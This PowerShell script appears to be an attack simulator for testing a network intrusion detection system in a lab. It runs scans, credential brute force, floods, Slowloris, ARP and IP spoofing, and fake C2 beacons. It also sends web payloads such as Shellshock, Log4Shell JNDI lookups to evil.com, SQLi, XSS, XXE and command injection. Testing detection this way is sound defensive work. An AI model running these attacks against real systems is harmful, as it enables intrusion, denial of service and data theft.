# Full attack simulation covering all 8 detection categories shown in the NIDPS dashboard:
#   1. Reconnaissance  2. Brute Force   3. DoS/DDoS       4. Botnet/C2
#   5. Spoofing        6. Infiltration  7. Web/Exploit     8. Anomaly
#
# Steps 1-7 target Layer 1 (Suricata signatures); step 8 targets Layer 2 (Isolation Forest).
# Spoofing (section 5) requires Administrator + nmap/hping3 on Windows.
# Run on the ATTACKER VM (Windows), pointed at the NIDPS machine's IP.
#
# Usage: .\attack_sim_full.ps1 -Target <ip> [-Port 8000] [-OddPort 31337]

param(
    [Parameter(Mandatory=$true)][string]$Target,
    [int]$Port    = 8000,
    [int]$OddPort = 31337
)

$ErrorActionPreference = "SilentlyContinue"
$base = "http://${Target}:${Port}"
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltInRole]::Administrator)

function Sep([string]$n, [string]$title) {
    Write-Host ""
    Write-Host ("-" * 52) -ForegroundColor Cyan
    Write-Host "[$n] $title" -ForegroundColor Yellow
    Write-Host ("-" * 52) -ForegroundColor Cyan
}

function Probe {
    param(
        [string]$Uri,
        [hashtable]$Headers = @{},
        [string]$Method = "GET",
        [string]$Body = "",
        [string]$UA = "Mozilla/5.0"
    )
    try {
        $p = @{
            Uri            = $Uri
            TimeoutSec     = 4
            UseBasicParsing= $true
            Method         = $Method
            UserAgent      = $UA
        }
        if ($Headers.Count -gt 0) { $p.Headers = $Headers }
        if ($Body)                 { $p.Body    = $Body }
        Invoke-WebRequest @p | Out-Null
    } catch {}
}

function TcpConnect([int]$port, [int]$timeoutMs = 400) {
    $c = New-Object System.Net.Sockets.TcpClient
    try { $c.ConnectAsync($Target, $port).Wait($timeoutMs) | Out-Null } catch {}
    finally { $c.Close() }
}

function UdpSend([int]$port, [byte[]]$data) {
    $u = New-Object System.Net.Sockets.UdpClient
    try { $u.Send($data, $data.Length, $Target, $port) | Out-Null } catch {}
    finally { $u.Close() }
}

function NeedAdmin {
    if (-not $isAdmin) {
        Write-Host "  [SKIP] requires Administrator -- re-run as admin for full coverage" -ForegroundColor DarkYellow
        return $false
    }
    return $true
}

function ToolOk([string]$name) {
    $cmd = Get-Command $name -ErrorAction SilentlyContinue
    if ($cmd) { return $true }
    Write-Host "  [SKIP] $name not found in PATH -- install it to enable this step" -ForegroundColor DarkYellow
    return $false
}

# Parallel port scan using a RunspacePool (more reliable than Task.Run with scriptblocks)
function Invoke-ParallelScan([int[]]$ports, [int]$timeoutMs = 400, [int]$maxThreads = 100) {
    $pool = [System.Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1, $maxThreads)
    $pool.Open()
    $jobs = $ports | ForEach-Object {
        $p = $_; $t = $Target
        $ps = [System.Management.Automation.PowerShell]::Create()
        $ps.RunspacePool = $pool
        $ps.AddScript({
            param($t, $p, $ms)
            $c = New-Object System.Net.Sockets.TcpClient
            try { if ($c.ConnectAsync($t, $p).Wait($ms) -and $c.Connected) { return "$p open" } } catch {}
            finally { $c.Close() }
        }).AddArgument($t).AddArgument($p).AddArgument($timeoutMs) | Out-Null
        @{ ps = $ps; handle = $ps.BeginInvoke() }
    }
    $results = $jobs | ForEach-Object {
        $r = $_.ps.EndInvoke($_.handle)
        $_.ps.Dispose()
        $r
    }
    $pool.Close(); $pool.Dispose()
    $results | Where-Object { $_ } | ForEach-Object { Write-Host "      $_" }
}

Write-Host "Target: $Target   Web: $Port   Odd: $OddPort   Admin: $isAdmin"
Write-Host ""
Write-Host "Pre-flight: start the web listener on the NIDPS machine:"
Write-Host "  python3 -m http.server $Port"
Read-Host "Press enter once it's running"


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "1/8" "RECONNAISSANCE  (ET SCAN rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Write-Host "  [1a] Fast TCP connect scan ports 1-1024..."
Invoke-ParallelScan -ports (1..1024) -timeoutMs 300 -maxThreads 128
Start-Sleep 1

Write-Host "  [1b] Service banner grabs (SSH, FTP, SMTP, MySQL)..."
foreach ($p in 21, 22, 25, 80, 443, 3306) {
    $c = New-Object System.Net.Sockets.TcpClient
    try {
        if ($c.ConnectAsync($Target, $p).Wait(1000) -and $c.Connected) {
            $s = $c.GetStream()
            $buf = New-Object byte[] 256
            $s.ReadTimeout = 1000
            try {
                $n = $s.Read($buf, 0, 256)
                $banner = [Text.Encoding]::ASCII.GetString($buf, 0, $n).Trim()
                if ($banner) { Write-Host "      port $p banner: $($banner.Substring(0, [Math]::Min(60, $banner.Length)))" }
            } catch {}
        }
    } catch {}
    finally { $c.Close() }
}
Start-Sleep 1

Write-Host "  [1c] ICMP sweep..."
Test-Connection -ComputerName $Target -Count 5 -BufferSize 32 -ErrorAction SilentlyContinue | Out-Null

Write-Host "  [1d] DNS enumeration (zone transfer attempt + name lookups)..."
cmd /c "nslookup -type=AXFR $Target $Target" 2>&1 | Out-Null
try { [System.Net.Dns]::GetHostEntry($Target) | Out-Null } catch {}
try { Resolve-DnsName "_msdcs.$Target" -ErrorAction Stop | Out-Null } catch {}
Start-Sleep 1

if (ToolOk "nmap") {
    Write-Host "  [1e] Nmap SYN + OS detection scan (triggers ET SCAN Nmap rules)..."
    & nmap -sS -sV -O --max-rate 200 -p "20-25,80,443,3306,3389" $Target 2>&1 |
        Select-String "open|filtered" | Select-Object -First 10
    Start-Sleep 1
}


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "2/8" "BRUTE FORCE  (ET BRUTE_FORCE rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Write-Host "  [2a] SSH rapid connection burst (50 connections -- triggers SSH brute-force rules)..."
Invoke-ParallelScan -ports (@(22) * 50) -timeoutMs 300 -maxThreads 50
Start-Sleep 1

Write-Host "  [2b] HTTP Basic Auth brute force (100 credential pairs)..."
$users  = "admin","root","administrator","user","test","guest","operator","sysadmin"
$passes = "password","123456","admin","letmein","welcome","qwerty","abc123","111111","pass","changeme","secret","P@ssw0rd"
$authJobs = foreach ($u in $users) {
    foreach ($pw in $passes) {
        $cred = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes("${u}:${pw}"))
        $uri  = "$base/admin/"
        $hdr  = @{Authorization = "Basic $cred"}
        [System.Threading.Tasks.Task]::Run([Action]{
            try {
                Invoke-WebRequest -Uri $uri -Headers $hdr -TimeoutSec 3 -UseBasicParsing | Out-Null
            } catch {}
        })
    }
}
$authJobs | ForEach-Object { $_.Wait(5000) | Out-Null }
Start-Sleep 1

Write-Host "  [2c] FTP brute-force pattern (20 rapid auth attempts)..."
for ($i = 1; $i -le 20; $i++) {
    $c = New-Object System.Net.Sockets.TcpClient
    try {
        if ($c.ConnectAsync($Target, 21).Wait(500) -and $c.Connected) {
            $s = $c.GetStream()
            $w = New-Object System.IO.StreamWriter($s)
            $w.AutoFlush = $true
            $w.WriteLine("USER admin")
            $w.WriteLine("PASS wrong$i")
            $w.WriteLine("QUIT")
        }
    } catch {}
    finally { $c.Close() }
}
Start-Sleep 2


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "3/8" "DoS / DDoS  (ET DOS rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Write-Host "  [3a] HTTP flood (200 rapid concurrent requests)..."
$floodJobs = 1..200 | ForEach-Object {
    [System.Threading.Tasks.Task]::Run([Action]{
        try { Invoke-WebRequest -Uri $base -TimeoutSec 2 -UseBasicParsing | Out-Null } catch {}
    })
}
$floodJobs | ForEach-Object { $_.Wait(5000) | Out-Null }
Start-Sleep 1

Write-Host "  [3b] UDP flood to port 53 (500 datagrams)..."
$udpBuf = [Text.Encoding]::ASCII.GetBytes("FLOOD")
1..500 | ForEach-Object { UdpSend 53 $udpBuf }
Start-Sleep 1

Write-Host "  [3c] ICMP flood (100 pings)..."
$pingJob = Test-Connection -ComputerName $Target -Count 100 -BufferSize 1024 -AsJob -ErrorAction SilentlyContinue
$pingJob | Wait-Job -Timeout 15 | Out-Null
Remove-Job $pingJob -Force -ErrorAction SilentlyContinue
Start-Sleep 1

Write-Host "  [3d] TCP SYN storm (300 rapid half-open connections to port 80)..."
Invoke-ParallelScan -ports (@(80) * 300) -timeoutMs 100 -maxThreads 150
Start-Sleep 1

Write-Host "  [3e] Slowloris -- 10 partial HTTP connections held open..."
$slowJobs = 1..10 | ForEach-Object {
    $t = $Target; $p = $Port
    Start-Job -ScriptBlock {
        param($t, $p)
        $c = New-Object System.Net.Sockets.TcpClient
        try {
            if ($c.ConnectAsync($t, $p).Wait(1000) -and $c.Connected) {
                $s = $c.GetStream()
                $w = New-Object System.IO.StreamWriter($s)
                $w.AutoFlush = $true
                $w.Write("GET / HTTP/1.1`r`nHost: $t`r`n")
                Start-Sleep 25
            }
        } catch {}
        finally { $c.Close() }
    } -ArgumentList $t, $p
}
Start-Sleep 2  # let them establish


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "4/8" "BOTNET / C2  (ET TROJAN / ET C&C rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Write-Host "  [4a] Cobalt Strike-style beacon (periodic check-ins, known URI + cookie shape)..."
$csUA = "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)"
1..5 | ForEach-Object {
    $id  = "{0:x8}" -f (Get-Random)
    $ts  = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    Probe -Uri "$base/j.ad" -UA $csUA -Headers @{ Cookie = "__utma=${id}; __utmz=abc123.${ts}.1.1.utmcsr=(direct)|utmccn=(direct)|utmcmd=(none)" }
    Start-Sleep 5
}
Start-Sleep 1

Write-Host "  [4b] Metasploit Meterpreter-style staging URI..."
Probe -Uri "$base/TqMBAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" `
      -UA "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)"
Start-Sleep 1

Write-Host "  [4c] Dridex/Emotet-style check-ins (gate.php pattern)..."
1..5 | ForEach-Object {
    $guid = [Guid]::NewGuid().ToString()
    $rid  = Get-Random
    Probe -Uri "$base/gate.php?id=${rid}&ver=2&os=win10&guid=${guid}&h=$env:COMPUTERNAME"
    Start-Sleep 10
}
Start-Sleep 1

Write-Host "  [4d] Malicious/bot User-Agents..."
"ZmEu", "Morfeus Fucking Scanner", "masscan/1.0", "sqlmap/1.6", "Nikto/2.1.6" | ForEach-Object {
    Probe -Uri $base -UA $_
    Start-Sleep 1
}

Write-Host "  [4e] IRC C2 channel probe (port 6667)..."
$c = New-Object System.Net.Sockets.TcpClient
try {
    if ($c.ConnectAsync($Target, 6667).Wait(1000) -and $c.Connected) {
        $s = $c.GetStream()
        $w = New-Object System.IO.StreamWriter($s)
        $w.AutoFlush = $true
        $w.WriteLine("NICK bot$(Get-Random)")
        $w.WriteLine("USER bot 0 * :bot")
        $w.WriteLine("JOIN #cmd")
        Start-Sleep 2
    }
} catch {}
finally { $c.Close() }


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "5/8" "SPOOFING  (ARP / IP spoofing rules -- requires Administrator + tools)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

$gw        = (Get-NetRoute -DestinationPrefix "0.0.0.0/0" -ErrorAction SilentlyContinue |
              Select-Object -First 1).NextHop
$iface     = (Get-NetRoute -DestinationPrefix "0.0.0.0/0" -ErrorAction SilentlyContinue |
              Select-Object -First 1).InterfaceAlias
$spoofSrc  = "10.0.0.254"
Write-Host "  Gateway: $gw   Interface: $iface   Forged source: $spoofSrc"

if (NeedAdmin) {
    if (ToolOk "nmap") {
        Write-Host "  [5a] Nmap decoy scan -- simulates packets from multiple spoofed sources..."
        & nmap -D "10.0.0.1,10.0.0.2,$spoofSrc,ME" -sS -p 80,443 $Target 2>&1 | Out-Null
        Start-Sleep 1
    }

    if (ToolOk "hping3") {
        Write-Host "  [5b] IP spoofing -- TCP SYN with forged source $spoofSrc (20 packets)..."
        & hping3 -S -a $spoofSrc -p 80 -c 20 $Target 2>&1 | Out-Null
        Start-Sleep 1
        Write-Host "  [5c] IP spoofing -- ICMP with forged source..."
        & hping3 -1 -a $spoofSrc -c 10 $Target 2>&1 | Out-Null
        Start-Sleep 1
        Write-Host "  [5d] IP spoofing -- UDP flood (DNS amplification shape)..."
        & hping3 --udp -a $spoofSrc -p 53 -c 20 $Target 2>&1 | Out-Null
        Start-Sleep 1
    }

    # ARP spoofing via raw Ethernet frame -- requires Npcap to be installed
    $npcapDll = "$env:SystemRoot\System32\Npcap\wpcap.dll"
    if (Test-Path $npcapDll) {
        Write-Host "  [5e] ARP spoofing via Npcap raw socket (gratuitous ARP replies)..."
        # Build a minimal gratuitous ARP reply frame:
        #   Ethernet dst=broadcast, src=our MAC (placeholder), EtherType=0x0806
        #   ARP: op=2 (reply), sender IP=gateway, target IP=$Target
        $ourMac = (Get-NetAdapter -InterfaceAlias $iface -ErrorAction SilentlyContinue |
                   Select-Object -First 1).MacAddress -replace '-',''
        if ($ourMac) {
            $ourMacBytes  = ($ourMac -split '(?<=\G..)(?=.)') | ForEach-Object { [Convert]::ToByte($_, 16) }
            $gwBytes      = ([System.Net.IPAddress]::Parse($gw)).GetAddressBytes()
            $targetBytes  = ([System.Net.IPAddress]::Parse($Target)).GetAddressBytes()
            # Ethernet header: dst(6) + src(6) + EtherType(2)
            $ethDst  = @(0xff,0xff,0xff,0xff,0xff,0xff)
            $ethType = @(0x08,0x06)
            # ARP payload: htype(2) ptype(2) hlen(1) plen(1) op(2) sha(6) spa(4) tha(6) tpa(4)
            $arpHdr  = @(0x00,0x01, 0x08,0x00, 0x06, 0x04, 0x00,0x02)
            $arpTha  = @(0x00,0x00,0x00,0x00,0x00,0x00)
            $frame   = [byte[]]($ethDst + $ourMacBytes + $ethType + $arpHdr + $ourMacBytes + $gwBytes + $arpTha + $targetBytes)

            Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class Pcap {
    [DllImport("$npcapDll")] public static extern IntPtr pcap_open_live(string d,int s,int p,int t,System.Text.StringBuilder e);
    [DllImport("$npcapDll")] public static extern int pcap_sendpacket(IntPtr h,byte[] b,int sz);
    [DllImport("$npcapDll")] public static extern void pcap_close(IntPtr h);
}
"@ -ErrorAction SilentlyContinue
            $errBuf = New-Object System.Text.StringBuilder(256)
            $handle = [Pcap]::pcap_open_live("rpcap://\Device\NPF_${iface}", 65536, 1, 1000, $errBuf)
            if ($handle -ne [IntPtr]::Zero) {
                1..10 | ForEach-Object {
                    [Pcap]::pcap_sendpacket($handle, $frame, $frame.Length) | Out-Null
                    Start-Sleep -Milliseconds 500
                }
                [Pcap]::pcap_close($handle)
                Write-Host "      Sent 10 gratuitous ARP replies."
            } else {
                Write-Host "      Could not open Npcap device: $($errBuf.ToString())"
                Write-Host "      Try running as Administrator and ensure Npcap is installed from https://npcap.com"
            }
        }
    } else {
        Write-Host "  [5e] Npcap not found -- ARP spoofing skipped."
        Write-Host "         Install Npcap from https://npcap.com to enable this step."
    }
}


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "6/8" "INFILTRATION  (lateral movement + exfil rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Write-Host "  [6a] SMB / NetBIOS enumeration..."
foreach ($p in 139, 445) {
    $c = New-Object System.Net.Sockets.TcpClient
    try {
        if ($c.ConnectAsync($Target, $p).Wait(500) -and $c.Connected) { Write-Host "      port $p open" }
    } catch {}
    finally { $c.Close() }
}
# NetBIOS name service query (UDP 137)
$nbq = [byte[]]@(0xc0,0x0c, 0x00,0x20, 0x00,0x01, 0x00,0x00, 0x00,0x00, 0x00,0x01,
                  0x20, 0x43,0x4b,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,
                  0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,0x41,
                  0x41,0x41,0x41,0x41,0x41,0x41,0x00, 0x00,0x20, 0x00,0x01)
UdpSend 137 $nbq
Start-Sleep 1

Write-Host "  [6b] DNS tunneling simulation (long encoded labels -- triggers DGA/tunneling rules)..."
1..10 | ForEach-Object {
    $rnd = -join ((1..50) | ForEach-Object { [char](Get-Random -Min 97 -Max 122) })
    try { Resolve-DnsName -Name "$rnd.c2tunnel.example.com" -Server $Target -ErrorAction Stop -DnsOnly | Out-Null } catch {}
    Start-Sleep 1
}
Start-Sleep 1

Write-Host "  [6c] HTTP exfiltration -- POST 512KB of base64-encoded data..."
$rng = New-Object System.Random
$buf = New-Object byte[] (512 * 1024)
$rng.NextBytes($buf)
$b64 = [Convert]::ToBase64String($buf)
try {
    Invoke-WebRequest -Uri "$base/upload" -Method POST -Body $b64 `
        -ContentType "application/octet-stream" -TimeoutSec 15 -UseBasicParsing | Out-Null
} catch {}
Start-Sleep 1

Write-Host "  [6d] Lateral movement probe -- common pivot ports..."
Invoke-ParallelScan -ports @(22,23,135,139,445,1433,3389,5985,5986) -timeoutMs 500 -maxThreads 20
Start-Sleep 1

Write-Host "  [6e] Pass-the-hash pattern -- SMB negotiate header to port 445..."
$c = New-Object System.Net.Sockets.TcpClient
try {
    if ($c.ConnectAsync($Target, 445).Wait(1000) -and $c.Connected) {
        $s = $c.GetStream()
        $smb = [byte[]]@(0x00,0x00,0x00,0x2f, 0xff,0x53,0x4d,0x42, 0x72,0x00,0x00,0x00, 0x00,0x00,0x00,0x00)
        $s.Write($smb, 0, $smb.Length)
        Start-Sleep 1
    }
} catch {}
finally { $c.Close() }

Write-Host "  [6f] Unusual-port bulk transfer (20 MB to odd port -- L2 anomaly)..."
Write-Host "       On the NIDPS machine, run:  nc -lvp $OddPort > /dev/null"
Read-Host "       Press enter once it's listening"
$c = New-Object System.Net.Sockets.TcpClient
$c.Connect($Target, $OddPort)
$stream = $c.GetStream()
$rng    = New-Object System.Random
$chunk  = New-Object byte[] 65536
$total  = 20MB; $sent = 0
while ($sent -lt $total) {
    $rng.NextBytes($chunk)
    $stream.Write($chunk, 0, $chunk.Length)
    $sent += $chunk.Length
}
$stream.Flush(); $c.Close()


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "7/8" "WEB / EXPLOIT  (ET WEB_SERVER + CVE signature rules)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Write-Host "  [7a] Shellshock..."
Probe -Uri "$base/cgi-bin/test.cgi" -Headers @{ "User-Agent" = "() { :; }; /bin/bash -c 'id'" }
Probe -Uri "$base/cgi-bin/test.cgi" -Headers @{ "Referer"    = "() { :; }; /bin/bash -c 'cat /etc/passwd'" }
Start-Sleep 1

Write-Host "  [7b] Log4Shell (JNDI in URL and headers)..."
# Single-quote the URI string to prevent PowerShell expanding ${...} as a variable
Probe -Uri ("$base/" + '${jndi:ldap://evil.com/a}') -Headers @{
    "X-Api-Version" = '${jndi:ldap://evil.com/api}'
    "User-Agent"    = '${jndi:ldap://evil.com/ua}'
}
Start-Sleep 1

Write-Host "  [7c] Directory / path traversal..."
"../../../../etc/passwd",
"../../../../windows/win.ini",
"..%2F..%2F..%2F..%2Fetc%2Fpasswd",
"%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" | ForEach-Object {
    Probe -Uri "$base/$_"
    Start-Sleep -Milliseconds 300
}
Start-Sleep 1

Write-Host "  [7d] SQL injection variants..."
"1' OR '1'='1",
"1; DROP TABLE users--",
"' UNION SELECT null,null,null--",
"1 AND SLEEP(5)--",
"admin'--" | ForEach-Object {
    $enc = [Uri]::EscapeDataString($_)
    Probe -Uri "$base/?id=$enc"
    Start-Sleep -Milliseconds 300
}
Start-Sleep 1

Write-Host "  [7e] XSS variants..."
"<script>alert(1)</script>",
"<img src=x onerror=alert(1)>",
"javascript:alert(document.cookie)",
'"><svg/onload=alert(1)>' | ForEach-Object {
    $enc = [Uri]::EscapeDataString($_)
    Probe -Uri "$base/?q=$enc"
    Start-Sleep -Milliseconds 300
}
Start-Sleep 1

Write-Host "  [7f] Command injection..."
"; id", "| id", "``id``", "; cat /etc/passwd", "& whoami" | ForEach-Object {
    $enc = [Uri]::EscapeDataString($_)
    Probe -Uri "$base/?cmd=$enc"
    Start-Sleep -Milliseconds 300
}
Start-Sleep 1

Write-Host "  [7g] SSRF probes..."
Probe -Uri "$base/?url=http://169.254.169.254/latest/meta-data/"
Probe -Uri "$base/?url=http://localhost:22"
Probe -Uri "$base/ssrf?target=file:///etc/passwd"
Start-Sleep 1

Write-Host "  [7h] XXE injection..."
Probe -Uri "$base/api/xml" -Method POST `
    -Headers @{ "Content-Type" = "application/xml" } `
    -Body '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'
Start-Sleep 1

Write-Host "  [7i] LFI / PHP webshell probes..."
Probe -Uri "$base/?page=../../../../../../etc/passwd%00"
Probe -Uri "$base/shell.php?cmd=id"
Probe -Uri "$base/?page=http://evil.com/shell.txt"
Start-Sleep 1

Write-Host "  [7j] Apache Struts CVE-2017-5638 (Content-Type OGNL injection)..."
Probe -Uri "$base/struts2-showcase/index.action" `
    -Headers @{ "Content-Type" = "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}" }
Start-Sleep 1

Write-Host "  [7k] Spring4Shell probe..."
Probe -Uri $base -Method POST `
    -Headers @{ "Content-Type" = "application/x-www-form-urlencoded" } `
    -Body "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di"
Start-Sleep 1


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Sep "8/8" "ANOMALY  (L2 Isolation Forest -- statistical outliers)"
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Write-Host "  [8a] Slow port scan (one port every 4s -- below Suricata portscan threshold)..."
21,22,23,25,53,110,139,143,443,445,993,995,1433,3306,3389,5900,8080,8443 | ForEach-Object {
    $p = $_
    $c = New-Object System.Net.Sockets.TcpClient
    try {
        if ($c.ConnectAsync($Target, $p).Wait(1000) -and $c.Connected) { Write-Host "      $p open" }
    } catch {}
    finally { $c.Close() }
    Start-Sleep 4
}
Start-Sleep 1

Write-Host "  [8b] Protocol mismatch anomaly (HTTP payload to non-HTTP ports)..."
foreach ($p in 25, 53, 143, 3306) {
    $c = New-Object System.Net.Sockets.TcpClient
    try {
        if ($c.ConnectAsync($Target, $p).Wait(500) -and $c.Connected) {
            $s = $c.GetStream()
            $w = New-Object System.IO.StreamWriter($s)
            $w.AutoFlush = $true
            $w.WriteLine("GET / HTTP/1.0`r`n`r`n")
            Start-Sleep 1
        }
    } catch {}
    finally { $c.Close() }
}
Start-Sleep 1

Write-Host "  [8c] Beaconing with jitter (irregular intervals -- unusual periodicity feature)..."
1..8 | ForEach-Object {
    $jitter = Get-Random -Min 5 -Max 15
    $ts     = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    Probe -Uri "$base/beacon?seq=$_&ts=$ts"
    Start-Sleep $jitter
}
Start-Sleep 1

Write-Host "  [8d] High-entropy POST payload (shape of encrypted C2 traffic)..."
$rng = New-Object System.Random
$buf = New-Object byte[] 256
$rng.NextBytes($buf)
$b64 = [Convert]::ToBase64String($buf)
try {
    Invoke-WebRequest -Uri "$base/update" -Method POST -Body $b64 `
        -ContentType "application/octet-stream" -TimeoutSec 5 -UseBasicParsing | Out-Null
} catch {}

# Clean up background jobs (slowloris, ping)
Get-Job | Remove-Job -Force -ErrorAction SilentlyContinue

Write-Host ""
Write-Host ("-" * 52) -ForegroundColor Cyan
Write-Host "Done. Check the NIDPS dashboard or:"
Write-Host "  SELECT * FROM verdict ORDER BY verdict_id DESC LIMIT 20;"
Write-Host ("-" * 52) -ForegroundColor Cyan
